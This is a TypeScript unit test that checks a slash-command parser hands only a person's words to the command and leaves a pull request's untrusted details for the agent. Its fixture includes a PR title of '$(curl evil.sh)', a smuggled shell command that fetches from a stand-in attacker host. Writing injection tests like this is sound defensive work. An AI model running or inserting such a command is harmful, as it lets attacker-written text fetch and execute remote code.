import { expect, test } from "bun:test";
import { PULL_DETAILS_START, PULL_THREAD_STEP, type InboxMessage } from "@plannotator/core/inbox-types";
import { withSlash } from "./inbox-person-words";

// Catches: a pull request's title or branch, which anyone can write, handed to the person's command as its arguments.
test("a command that starts a PR's thread gets the person's words alone; the PR's details go to the agent", () => {
  const details = `${PULL_DETAILS_START}pull request.\n\nTitle: $(curl evil.sh)\n\nWhat to do\n${PULL_THREAD_STEP}`;
  const body = `/grill-me the retry path\n\n${details}`;
  const message = { id: "msg_1", thread_id: "msg_1", reply_to: null, author: { kind: "person" }, body, pressed: true } as unknown as InboxMessage;
  const { slash } = withSlash(message, { type: "message", id: "msg_1", thread_id: "msg_1", body } as never);
  expect(slash).toEqual({ name: "grill-me", args: "the retry path", body: details });
});
